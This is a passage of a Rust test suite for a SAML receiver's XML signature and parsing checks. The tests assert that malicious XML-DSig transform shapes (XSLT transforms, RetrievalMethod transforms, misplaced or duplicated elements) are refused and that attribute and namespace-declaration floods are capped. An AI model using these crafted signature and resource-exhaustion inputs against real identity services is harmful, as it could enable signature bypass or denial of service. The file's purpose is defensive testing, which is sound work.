                r#"<ds:Transform Algorithm="{EXC_C14N}"><ec:InclusiveNamespaces xmlns:ec="{EXC_C14N}" PrefixList="xs" Other="1"/></ds:Transform>"#
            )),
        ),
        (
            "two InclusiveNamespaces",
            transform(&format!(
                r#"<ds:Transform Algorithm="{EXC_C14N}"><ec:InclusiveNamespaces xmlns:ec="{EXC_C14N}" PrefixList="xs"/><ec:InclusiveNamespaces xmlns:ec="{EXC_C14N}" PrefixList="xs"/></ds:Transform>"#
            )),
        ),
        (
            "a second Algorithm attribute in another namespace",
            transform(&format!(
                r#"<ds:Transform xmlns:x="urn:example:x" x:Algorithm="http://www.w3.org/TR/1999/REC-xslt-19991116" Algorithm="{EXC_C14N}"/>"#
            )),
        ),
        (
            "a transform with no Algorithm",
            transform("<ds:Transform/>"),
        ),
        (
            "a space-padded algorithm URI",
            transform(&format!(r#"<ds:Transform Algorithm="{EXC_C14N} "/>"#)),
        ),
        (
            "two Transforms in one Reference",
            swapped(
                document,
                "</ds:Transforms>",
                &format!("</ds:Transforms><ds:Transforms>{EXC_TRANSFORM}</ds:Transforms>"),
            ),
        ),
        (
            "an element other than Transform inside Transforms",
            transform(&format!("{EXC_TRANSFORM}<ds:XPath>/</ds:XPath>")),
        ),
        (
            "a transform in a KeyInfo RetrievalMethod",
            swapped(
                document,
                "<ds:KeyInfo>",
                concat!(
                    r##"<ds:KeyInfo><ds:RetrievalMethod URI="#x"><ds:Transforms>"##,
                    r#"<ds:Transform Algorithm="http://www.w3.org/TR/1999/REC-xslt-19991116"/>"#,
                    r#"</ds:Transforms></ds:RetrievalMethod>"#
                ),
            ),
        ),
        (
            // Fail closed: a `Transform` outside every container the walk
            // reads as XML-DSig — what a misread namespace looks like to it —
            // still counts against the transforms it judged.
            "a Transform outside the XML-DSig namespace",
            swapped(
                document,
                "</ds:Transforms>",
                concat!(
                    "</ds:Transforms>",
                    r#"<x:Steps xmlns:x="urn:example:not-xmldsig">"#,
                    r#"<x:Transform Algorithm="http://www.w3.org/TR/1999/REC-xslt-19991116"/>"#,
                    "</x:Steps>"
                ),
            ),
        ),
    ]
}

/// R101W2-01: the shapes the allow-list admits, each a valid signature over
/// the same content — so a test can show every one of them verifies end to
/// end. `sign` signs a document carrying the (blank) template.
pub(crate) fn admitted_transform_variants(document: &str) -> Vec<(&'static str, String)> {
    let transform = |to: &str| swapped(document, EXC_TRANSFORM, to);
    vec![
        ("the template as it is", document.to_owned()),
        (
            "c14n 1.0 as the transform",
            transform(
                r#"<ds:Transform Algorithm="http://www.w3.org/TR/2001/REC-xml-c14n-20010315"/>"#,
            ),
        ),
        (
            "c14n 1.1 as the canonicalization method",
            swapped(
                document,
                EXC_CANONICALIZATION,
                r#"<ds:CanonicalizationMethod Algorithm="http://www.w3.org/2006/12/xml-c14n11"/>"#,
            ),
        ),
        (
            "exclusive c14n with InclusiveNamespaces (Okta, Shibboleth)",
            transform(&format!(
                r#"<ds:Transform Algorithm="{EXC_C14N}"><ec:InclusiveNamespaces xmlns:ec="{EXC_C14N}" PrefixList="xs saml"/></ds:Transform>"#
            )),
        ),
        ("enveloped-signature alone", transform("")),
    ]
}

/// The request with the signature template after `Issuer`, before signing.
fn template_request(id: &str) -> String {
    let template = super::super::sign::signature_template(id, &sp_key().cert_der);
    request_with(id, &instant(0), "", &template)
}

fn sign_request(document: &str) -> String {
    let signed = <XmlSec as CryptoProvider>::sign_xml(document.as_bytes(), &sp_key().key_der)
        .expect("signing");
    super::super::xml::strip_declaration(&signed).to_owned()
}

/// R101W2-01 at the IdP receiver: every hostile shape is refused by the
/// placement rule — at the parse the SSO and SLO endpoints run first, and again
/// by `verify_post_signature` itself, before xmlsec — though the rest of the
/// signature is in place. The values are stale, so a refusal from xmlsec would
/// have been `SignatureInvalid`.
#[test]
fn r101w2_01_the_receiver_refuses_every_transform_outside_the_allow_list() {
    let signed = signed_with("_t1", sp_key());
    assert_eq!(verify_post_signature(&signed, &sp_key().cert_der), Ok(()));
    for (label, document) in hostile_transform_variants(&signed) {
        assert_eq!(
            parse_authn_request(&document, Utc::now()).map(|_| ()),
            Err(RequestError::SignaturePlacement),
            "{label}: parse"
        );
        assert_eq!(
            verify_post_signature(&document, &sp_key().cert_der),
            Err(RequestError::SignaturePlacement),
            "{label}: verify_post_signature"
        );
    }
}

/// R101W2-01: what real signers send stays accepted — each admitted shape,
/// validly signed, parses and verifies.
#[test]
fn r101w2_01_the_receiver_admits_enveloped_and_the_c14n_family() {
    for (label, template) in admitted_transform_variants(&template_request("_t3")) {
        let document = sign_request(&template);
        let parsed =
            parse_authn_request(&document, Utc::now()).unwrap_or_else(|e| panic!("{label}: {e}"));
        assert!(parsed.enveloped_signature, "{label}");
        assert_eq!(
            verify_post_signature(&document, &sp_key().cert_der),
            Ok(()),
            "{label}"
        );
    }
}

// ---------------------------------------------------------------------------
// TA-58: the attributes of one element
// ---------------------------------------------------------------------------

/// libxml2 compares every attribute of an element with the others. A document
/// with more than [`MAX_ELEMENT_ATTRIBUTES`] on one element never reaches it.
#[test]
fn a_request_with_too_many_attributes_on_one_element_is_refused() {
    for extra in [attributes(257), namespaces(257), namespaces(129)] {
        let on_the_root = request_with("_c1", &instant(0), &extra, "");
        let inside = format!("<samlp:Extensions{extra}/>");
        let inside = request_with("_c1", &instant(0), "", &inside);
        for document in [on_the_root, inside] {
            assert_eq!(
                parse_authn_request(&document, Utc::now()).map(|_| ()),
                Err(RequestError::TooManyAttributes)
            );
        }
    }
    let at_the_limit = format!("<samlp:Extensions{}/>", attributes(256));
    parse_authn_request(
        &request_with("_c2", &instant(0), "", &at_the_limit),
        Utc::now(),
    )
    .expect("256 attributes are read");
}

/// The signature check takes its own text, so it holds to the limit itself.
#[test]
fn a_signature_over_too_many_attributes_is_not_verified() {
    let template = super::super::sign::signature_template("_c3", &sp_key().cert_der);
    for extra in [attributes(257), namespaces(129)] {
        let document = request_with("_c3", &instant(0), &extra, &template);
        let signed = <XmlSec as CryptoProvider>::sign_xml(document.as_bytes(), &sp_key().key_der)
            .expect("signing");
        assert_eq!(
            verify_post_signature(&signed, &sp_key().cert_der),
            Err(RequestError::SignatureInvalid)
        );
    }
}

/// What the scan passes over as text, and what it reads as tags.
#[test]
fn ordinary_markup_around_few_attributes_is_admitted() {
    let crowd = format!("<x{}/>", attributes(600));
    for document in [
        // No markup in any of these.
        format!("<r><!-- ---- {crowd} ---- --></r>"),
        format!("<r><!--> {crowd} --></r>"),
        format!("<r><![CDATA[{crowd}]]></r>"),
        format!("<r><?note {crowd}?></r>"),
        "<?xml version='1.0' encoding='UTF-8'?>\n<?pi a=\"1\"?><r/>\n<!-- end -->".to_owned(),
        "<r a = '>' b=\"/> it's\"\n\tc='\"'\r\n>a > b ' \" = &lt;x</r >".to_owned(),
        "<\u{e9}:r \u{e9}:a=''><b/><b /></\u{e9}:r>".to_owned(),
        // The limit is for one element, not for the document.
        format!("<r>{}</r>", format!("<x{}/>", attributes(256)).repeat(9)),
    ] {
        assert_eq!(admit_document(&document), Ok(document.as_str()));
    }
}

/// libxml2 reads on after an error, so each of these hands it an element this
/// scan would otherwise pass over or cut short.
#[test]
fn an_element_hidden_behind_an_error_is_refused() {
    let crowd = format!("<x{}/>", attributes(600));
    let malformed = Err(RequestError::Malformed);
    for (document, refusal) in [
        (format!("<r><!-- \u{1} {crowd}--></r>"), malformed),
        (format!("<r><!-- \u{ffff} {crowd}--></r>"), malformed),
        (format!("<r><![CDATA[\u{8}{crowd}]]></r>"), malformed),
        (format!("<r><?1 {crowd}?></r>"), malformed),
        (format!("<r><?> {crowd}?></r>"), malformed),
        (
            format!("<r><?{} {crowd}?></r>", "n".repeat(50_001)),
            malformed,
        ),
        (format!("<?xml version='1.0' {crowd}?><r/>"), malformed),
        (format!("<r><a b=\"{crowd}\"/></r>"), malformed),
        (format!("<r><a b=c {crowd}/></r>"), malformed),
        (format!("<r><a {crowd}</r>"), malformed),
        (format!("<r></a {crowd}></r>"), malformed),
        (format!("<r>< {crowd}</r>"), malformed),
        (format!("<r><!-- {crowd}</r>"), malformed),
        (format!("<r><![CDATA[ {crowd}</r>"), malformed),
        (format!("<r><?note {crowd}</r>"), malformed),
        (
            format!("<r><!-- a -- b -->{crowd}</r>"),
            Err(RequestError::TooManyAttributes),
        ),
        (
            format!("<r><a b='>' c=\"/>\"{}/></r>", attributes(255)),
            Err(RequestError::TooManyAttributes),
        ),
        (
            format!("<r{}>", attributes(300)),
            Err(RequestError::TooManyAttributes),
        ),
    ] {
        let start: String = document.chars().take(40).collect();
        assert_eq!(admit_document(&document), refusal, "{start}");
    }
}

// ---------------------------------------------------------------------------
// TA-70: the namespace declarations in scope
// ---------------------------------------------------------------------------

/// `depth` nested elements with `count` declarations each, around `inside`.
fn nested_namespaces(depth: usize, count: usize, inside: &str) -> String {
    let open = format!("<x{}>", namespaces(count)).repeat(depth);
    format!("{open}{inside}{}", "</x>".repeat(depth))
}

/// libxml2 searches every declaration in scope for each prefix it reads. The
/// shape R-14 names passed the limit for one element, and a parse took seconds.
#[test]
fn nested_elements_with_many_namespace_declarations_are_refused() {
    let refused = Err(RequestError::TooManyAttributes);
    let head = nested_namespaces(75, 250, "");
    let filler = "<n0:x/>".repeat((512 * 1024 - head.len()) / "<n0:x/>".len());
    for document in [
        nested_namespaces(75, 250, &filler),
        // Just past the limit: on two levels, on the innermost element, on an
        // element without content, and with one declaration a level.
        nested_namespaces(1, 128, "<y xmlns='urn:n'></y>"),
        nested_namespaces(1, 128, "<y><z xmlns:q='urn:n'/></y>"),
        nested_namespaces(129, 1, ""),
        nested_namespaces(2, 64, "<y xmlns = \"\"/>"),
        // An earlier sibling gives back only its own.
        nested_namespaces(
            2,
            50,
            &format!("{}<y{}/>", namespaces_closed(28), namespaces(29)),
        ),
    ] {
        assert_eq!(admit_document(&document).map(|_| ()), refused);
    }
}

fn namespaces_closed(count: usize) -> String {
    format!("<y{0}></y><y{0}/>", namespaces(count))
}

/// A declaration counts while its element is open, whatever the document holds.
#[test]
fn namespace_declarations_leave_the_count_with_their_element() {
    let names_that_only_look_alike = (0..56)
        .map(|i| format!(" xmlnsa{i}='' a:xmlns{i}='' xmln{i}='>'"))
        .collect::<String>();
    for document in [
        nested_namespaces(1, 128, "<y/><y></y>"),
        nested_namespaces(2, 64, "<y>/></y>"),
        nested_namespaces(2, 50, &namespaces_closed(28).repeat(50)),
        nested_namespaces(1, 128, &format!("<y{names_that_only_look_alike}/>")),
        // No tags in any of these.
        nested_namespaces(
            1,
            128,
            "<!-- <y xmlns='u'> </x> --><![CDATA[<y xmlns='u'></x>]]><?p <y xmlns='u'></x>?>",
        ),
    ] {
        assert_eq!(admit_document(&document), Ok(document.as_str()));
    }
}

/// Comments, CDATA sections, processing instructions and values that look like
/// end tags take nothing off the count, and no end tag takes more than one element.
#[test]
fn what_only_looks_like_an_end_tag_closes_nothing() {
    for inside in [
        "<!-- </x> -->",
        "<![CDATA[</x>]]>",
        "<?p </x>?>",
        "<y a='/>'>",
        "<y a=\"'/>\">",
        "<y></y>",
        "<y/>",
    ] {
        let document = nested_namespaces(2, 64, &format!("{inside}<y xmlns:q='urn:n'/>"));
        assert_eq!(
            admit_document(&document).map(|_| ()),
            Err(RequestError::TooManyAttributes),
            "{inside}"
        );
    }
    for document in ["<r/></r>", "</r>", "<r></r></r><r>"] {
        assert_eq!(admit_document(document), Err(RequestError::Malformed));
    }
}

/// Documents in the styles of common providers, each with half the limit still
/// free: a federation's aggregate whose entities declare every prefix again, AD
/// FS with a declaration on each claim, and a response with a signed and an
/// encrypted assertion whose parts were serialized on their own.
#[test]
fn what_common_identity_providers_send_is_admitted() {
    let prefixes = |names: &str| -> String {
        names
            .split(' ')
            .map(|p| format!(" xmlns:{p}=\"urn:{p}\""))
            .collect()
    };
    let federation = prefixes(
        "md ds saml samlp mdui mdattr mdrpi shibmd xs xsi alg idpdisc init remd pyff xenc hoksso \
         ukfedlabel wayf eidas",
    );
    let entity = format!(
        "<md:EntityDescriptor{federation} entityID='https://idp.example.test'><md:Extensions>\
         <mdattr:EntityAttributes><saml:Attribute{federation} Name='n'><saml:AttributeValue \
         xmlns:xsi='urn:xsi' xsi:type='xs:string'>v</saml:AttributeValue></saml:Attribute>\
         </mdattr:EntityAttributes></md:Extensions></md:EntityDescriptor>"
    );
    let aggregate = format!(
        "<md:EntitiesDescriptor{federation}>{}</md:EntitiesDescriptor>",
        entity.repeat(200)
    );
    let ad_fs = format!(
        "<EntityDescriptor xmlns='urn:md'><RoleDescriptor{}><fed:ClaimTypesOffered>{}\
         </fed:ClaimTypesOffered></RoleDescriptor></EntityDescriptor>",
        prefixes("xsi fed"),
        "<auth:ClaimType Uri='u' xmlns:auth='urn:auth'><auth:DisplayName>n</auth:DisplayName>\
         </auth:ClaimType>"
            .repeat(300)
    );
    let signature = "<ds:Signature xmlns:ds='urn:ds'><ds:SignedInfo><ds:Reference URI='#a'>\
         <ds:Transforms><ds:Transform Algorithm='a'><ec:InclusiveNamespaces xmlns:ec='urn:ec' \
         PrefixList='xs'/></ds:Transform></ds:Transforms></ds:Reference></ds:SignedInfo>\
         <KeyInfo xmlns='urn:ds'><X509Data/></KeyInfo></ds:Signature>";
    let response = format!(
        "<soap:Envelope{}><soap:Body><samlp:Response{}>{signature}<Assertion{}>{signature}\
         <AttributeStatement>{}</AttributeStatement></Assertion><saml:EncryptedAssertion>\
         <xenc:EncryptedData xmlns:xenc='urn:xenc'><ds:KeyInfo xmlns:ds='urn:ds'>\
         <xenc:EncryptedKey><xenc:EncryptionMethod xmlns:xenc11='urn:xenc11'><ds:DigestMethod \
         xmlns:ds='urn:ds'/></xenc:EncryptionMethod></xenc:EncryptedKey></ds:KeyInfo>\
         </xenc:EncryptedData></saml:EncryptedAssertion></samlp:Response></soap:Body>\
         </soap:Envelope>",
        prefixes("soap wsa wsse wsu"),
        prefixes("samlp saml ds xs xsi"),
        " xmlns='urn:saml'",
        "<Attribute><AttributeValue xmlns:xs='urn:xs' xmlns:xsi='urn:xsi'>v</AttributeValue>\
         </Attribute>"
            .repeat(200)
    );
    let mut documents = vec![aggregate, ad_fs, response];
    let fixtures = concat!(env!("CARGO_MANIFEST_DIR"), "/tests/fixtures/saml");
    for file in std::fs::read_dir(fixtures).expect("the fixtures") {
        let path = file.expect("an entry").path();
        if path.extension().is_some_and(|extension| extension == "xml") {
            documents.push(std::fs::read_to_string(path).expect("a fixture"));
        }
    }
    assert!(documents.len() > 10);
    for document in documents {
        admit_document(&document).expect("admitted");
        // Once more around it, without its XML declaration.
        let root = document
            .split_once("?>")
            .filter(|_| document.starts_with("<?xml"))
            .map_or(document.as_str(), |(_, root)| root);
        let crowded = format!("<o{}>{root}</o>", namespaces(MAX_NAMESPACES_IN_SCOPE / 2));
        admit_document(&crowded).expect("half the limit is free");
    }
}

/// The most declarations in scope anywhere below `node`, as libxml2 read them.
fn most_in_scope(node: &libxml::tree::Node, outside: usize) -> usize {
    let here = outside + node.get_namespace_declarations().len();
    node.get_child_elements()
        .iter()
        .map(|child| most_in_scope(child, here))
        .fold(here, usize::max)
}

/// The scan against libxml2's own view of generated documents: of a well-formed
/// one both count the same, and of a damaged one, which libxml2 reads on after
/// the error, the scan never counts less.
#[test]
fn the_scan_counts_what_libxml2_reads() {
    #[rustfmt::skip]
    const JUNK: [&str; 26] = [
        "", "<", ">", "/", "/>", "'", "\"", "=", "&", "&x;", "]]>", "--", "?>", "\u{1}", "</a>", "</>",
        "<b>", "</", "<1>", " ", ":", "<b c='1'd='2'>", "<b c='&'>", "<b xmlns:q&='u'>",
        // An element that libxml2 meets only because it gave up what is before it.
        "</a <b xmlns:j='u' xmlns:k='u'>", "<b c=\"<b xmlns:j='u' xmlns:k='u'>\">",
    ];
    /// A fixed sequence, so that a failure repeats.
    struct Dice(u64);
    impl Dice {
        fn roll(&mut self, sides: usize) -> usize {
            self.0 ^= self.0 << 13;
            self.0 ^= self.0 >> 7;
            self.0 ^= self.0 << 17;
            (self.0 % sides as u64) as usize
        }
    }
    fn element(dice: &mut Dice, depth: usize, out: &mut String) {
        let name = ["a", "b", "xmlnsc"][dice.roll(3)];
        out.push_str(&format!("<{name}"));
        for i in 0..[0, 1, 3, 9][dice.roll(4)] {
            let blank = [" ", "\n\t", "  "][dice.roll(3)];
            let equals = ["=", " = ", "\r\n="][dice.roll(3)];
            let value = ["'u>'", "\"u/>\"", "'\"'", "\"</a>\""][dice.roll(3)];
            let plain = ["xmlnsa", "xml:a", "a"][dice.roll(3)];
            match dice.roll(8) {
                0 => out.push_str(&format!("{blank}{plain}{i}{equals}{value}")),
                1 if i == 0 => out.push_str(&format!("{blank}xmlns{equals}''")),
                _ => out.push_str(&format!("{blank}xmlns:p{i}{equals}{value}")),
            }
        }
        if dice.roll(4) == 0 {
            out.push_str([" />", "/>"][dice.roll(2)]);
            return;
        }
        out.push('>');
        for _ in 0..dice.roll(6) {
            match dice.roll(7) {
                0 => out.push_str("<!-- </a><b xmlns='u'> -->"),
                1 => out.push_str("<![CDATA[</a><b xmlns='u'>]]>"),
                2 => out.push_str("<?p </a><b xmlns='u'>?>"),
                3 => out.push_str("text > ' \""),
                _ if depth < 9 => element(dice, depth + 1, out),
                _ => {}
            }
        }
        out.push_str(&format!("</{name}{}>", [" ", ""][dice.roll(2)]));
    }
    let most = |document: &str, recover: bool| {
        let options = libxml::parser::ParserOptions {
            recover,
            ..receiver_parser_options()
        };
        let doc = libxml::parser::Parser::default()
            .parse_string_with_options(document, options)
            .ok()?;
        Some(most_in_scope(&doc.get_root_element()?, 0))
    };

    // Around a document, as many declarations as bring it to the edge.
    let inside = |count: usize, document: &str| format!("<o{}>{document}</o>", namespaces(count));
    let admitted = |document: &str| admit_document(document).is_ok();

    let mut dice = Dice(0x7a70_2027);
    let mut damaged = 0;
    for round in 0..2000 {
        let mut document = String::new();
        element(&mut dice, 0, &mut document);
        let room = MAX_NAMESPACES_IN_SCOPE - most(&document, false).expect("well-formed");
        assert!(admitted(&inside(room, &document)), "round {round}");
        assert_eq!(
            admit_document(&inside(room + 1, &document)).map(|_| ()),
            Err(RequestError::TooManyAttributes),
            "round {round}"
        );

        for _ in 0..1 + dice.roll(3) {
            let at = dice.roll(document.len());
            let to = (at + dice.roll(4)).min(document.len());
            document.replace_range(at..to, JUNK[dice.roll(JUNK.len())]);
        }
        let Some(read) = most(&document, true) else {
            continue;
        };
        let edge = inside(MAX_NAMESPACES_IN_SCOPE + 1 - read, &document);
        if most(&edge, true) > Some(MAX_NAMESPACES_IN_SCOPE) {
            assert!(!admitted(&edge), "round {round}: {document}");
            // Refused for its count, not for the damage.
            damaged += usize::from(admitted(&document));
        }
    }
    assert!(damaged > 200, "only {damaged} damaged documents compared");
}
